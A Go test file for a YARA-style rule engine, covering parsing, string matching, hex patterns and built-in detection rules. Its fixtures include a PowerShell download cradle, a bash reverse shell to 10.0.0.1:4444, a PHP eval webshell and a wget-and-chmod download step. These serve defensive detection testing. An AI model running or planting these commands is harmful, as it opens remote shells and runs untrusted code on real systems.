package rules

import (
	"bytes"
	"strings"
	"testing"
)

func scan(t *testing.T, src string, data []byte) []Match {
	t.Helper()
	rs, err := Parse(src)
	if err != nil {
		t.Fatal(err)
	}
	ms, err := rs.Scan(bytes.NewReader(data), int64(len(data)))
	if err != nil {
		t.Fatal(err)
	}
	return ms
}

func TestTextModifiersAndConditions(t *testing.T) {
	src := `rule r { strings: $a = "Hello" nocase $b = "w\x00o\x00" $c = "world" fullword condition: $a and #a == 2 and $c and filesize < 1KB }`
	data := []byte("hello HELLO say world! ")
	if ms := scan(t, src, data); len(ms) != 1 {
		t.Fatalf("want match: %+v", ms)
	}
	// fullword: "worldly" must not satisfy $c
	if ms := scan(t, src, []byte("hello HELLO worldly")); len(ms) != 0 {
		t.Fatal("fullword failed")
	}
	// wide
	w := `rule w { strings: $a = "AB" wide condition: $a }`
	if ms := scan(t, w, []byte("xxA\x00B\x00yy")); len(ms) != 1 {
		t.Fatal("wide failed")
	}
	if ms := scan(t, w, []byte("xxAByy")); len(ms) != 0 {
		t.Fatal("wide must not match ascii")
	}
}

func TestHexWildcardsAndJumps(t *testing.T) {
	src := `rule h { strings: $a = { 4D 5A ?? 00 [2-4] 50 45 } condition: $a at 0 }`
	data := append([]byte{0x4D, 0x5A, 0x90, 0x00, 1, 2, 3}, 'P', 'E')
	if ms := scan(t, src, data); len(ms) != 1 {
		t.Fatal("hex with jump should match")
	}
	data[2] = 0x90
	data[3] = 0x01 // 4th byte breaks the literal 00
	if ms := scan(t, src, data); len(ms) != 0 {
		t.Fatal("hex must not match")
	}
	if _, err := Parse(`rule x { strings: $a = { ?? 41 } condition: $a }`); err == nil {
		t.Fatal("hex starting with wildcard must be rejected")
	}
}

func TestRegexAndSets(t *testing.T) {
	src := `rule re { strings: $u = /https?:\/\/[a-z0-9.]+\.ru\// $x1 = "foo" $x2 = "bar" $y = "zzz" condition: $u and 2 of ($x*) and not $y }`
	if ms := scan(t, src, []byte("see http://evil.example.ru/p foo bar")); len(ms) != 1 {
		t.Fatal("regex/sets failed")
	}
	if ms := scan(t, src, []byte("http://evil.example.ru/ foo")); len(ms) != 0 {
		t.Fatal("2 of ($x*) must need two")
	}
	if ms := scan(t, src, []byte("http://evil.example.ru/ foo bar zzz")); len(ms) != 0 {
		t.Fatal("not must exclude")
	}
}

func TestUintAndMagic(t *testing.T) {
	src := `rule pe { condition: uint16(0) == 0x5A4D and uint32(4) == 0x04030201 and uint16be(0) == 0x4D5A }`
	data := []byte{'M', 'Z', 0, 0, 1, 2, 3, 4}
	if ms := scan(t, src, data); len(ms) != 1 {
		t.Fatal("uint reads failed")
	}
	if ms := scan(t, src, []byte("MZ")); len(ms) != 0 {
		t.Fatal("out-of-range read must be false")
	}
}

func TestChunkBoundary(t *testing.T) {
	data := make([]byte, chunk+4096)
	copy(data[chunk-3:], "NEEDLE")
	src := `rule n { strings: $a = "NEEDLE" condition: #a == 1 }`
	if ms := scan(t, src, data); len(ms) != 1 {
		t.Fatalf("boundary match lost or duplicated: %+v", ms)
	}
}

func TestParseErrors(t *testing.T) {
	bad := map[string]string{
		"no condition":   `rule a { strings: $a = "x" }`,
		"unknown string": `rule a { strings: $a = "x" condition: $b }`,
		"bad section":    `rule a { foo: 1 condition: true }`,
		"dup":            `rule a { strings: $a = "x" $a = "y" condition: $a }`,
		"unterminated":   `rule a { strings: $a = "x condition: $a }`,
		"trailing":       `rule a { condition: true true }`,
	}
	for name, src := range bad {
		if _, err := Parse(src); err == nil {
			t.Fatalf("%s: expected error", name)
		}
	}
	if _, err := Parse(`rule a { condition: true } // fim
/* c */ rule b : t1 t2 { meta: description = "d" n = 3 condition: false }`); err != nil {
		t.Fatal(err)
	}
}

func TestBuiltinRulesCompileAndFire(t *testing.T) {
	rs, err := Builtin()
	if err != nil || len(rs.Rules) < 10 {
		t.Fatalf("%v %d", err, len(rs.Rules))
	}
	cases := map[string]string{
		"PowerShell_Download_Cradle":  "powershell -c IEX (New-Object Net.WebClient).DownloadString('http://x')",
		"Linux_Reverse_Shell_Strings": "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1",
		"Webshell_PHP_Eval_Input":     "<?php eval($_POST['x']); ?>",
		"Android_Test_Keys_Build":     "ro.build.tags=test-keys\n",
		"Private_Key_Material":        "-----BEGIN RSA PRIVATE KEY-----\nMIIEowIBAAKCAQEAu1SU1LfVLPHCozMxH2Mo4lgOEePzNm0tRgeLezV6ffAt0gunVTLw7onLRnrq0\n",
		"Shell_Download_And_Execute":  "wget http://x.example/a -O /tmp/a; chmod +x /tmp/a",
		"Embedded_PE_In_Non_PE":       "junk MZ" + strings.Repeat("\x00", 70) + "This program cannot be run in DOS mode junk",
	}
	for want, content := range cases {
		ms, _ := rs.Scan(strings.NewReader(content), int64(len(content)))
		var ok bool
		for _, m := range ms {
			ok = ok || m.Rule == want
		}
		if !ok {
			t.Fatalf("%s did not fire on %q (got %+v)", want, content, ms)
		}
	}
	// benign content must not trigger anything
	benign := "The quick brown fox jumps over the lazy dog. Hello world, this is a plain text file."
	if ms, _ := rs.Scan(strings.NewReader(benign), int64(len(benign))); len(ms) != 0 {
		t.Fatalf("false positives on benign text: %+v", ms)
	}
	// a real MZ file that contains the DOS message is NOT "embedded PE in non-PE"
	pe := append([]byte("MZ"), append(make([]byte, 70), []byte("This program cannot be run in DOS mode")...)...)
	for _, m := range func() []Match { x, _ := rs.Scan(bytes.NewReader(pe), int64(len(pe))); return x }() {
		if m.Rule == "Embedded_PE_In_Non_PE" {
			t.Fatal("PE flagged as embedded PE")
		}
	}
}

func TestBuiltinFalsePositivesFound_InRealSystemFiles(t *testing.T) {
	rs, _ := Builtin()
	fire := func(name, content string) bool {
		ms, _ := rs.Scan(strings.NewReader(content), int64(len(content)))
		for _, m := range ms {
			if m.Rule == name {
				return true
			}
		}
		return false
	}
	// a compiled tool (ELF) that merely carries strings of other platforms
	elf := "\x7fELF" + strings.Repeat("\x00", 20) + " Invoke-Expression Net.WebClient DownloadString "
	if fire("PowerShell_Download_Cradle", elf) {
		t.Fatal("PowerShell rule must not fire on ELF binaries")
	}
	elfKey := "\x7fELF -----BEGIN PRIVATE KEY----- parsing header only"
	if fire("Private_Key_Material", elfKey) {
		t.Fatal("bare key header (no body) must not fire")
	}
	if fire("Embedded_PE_In_Non_PE", "text mentioning This program cannot be run in DOS mode only") {
		t.Fatal("message without MZ header must not fire")
	}
}
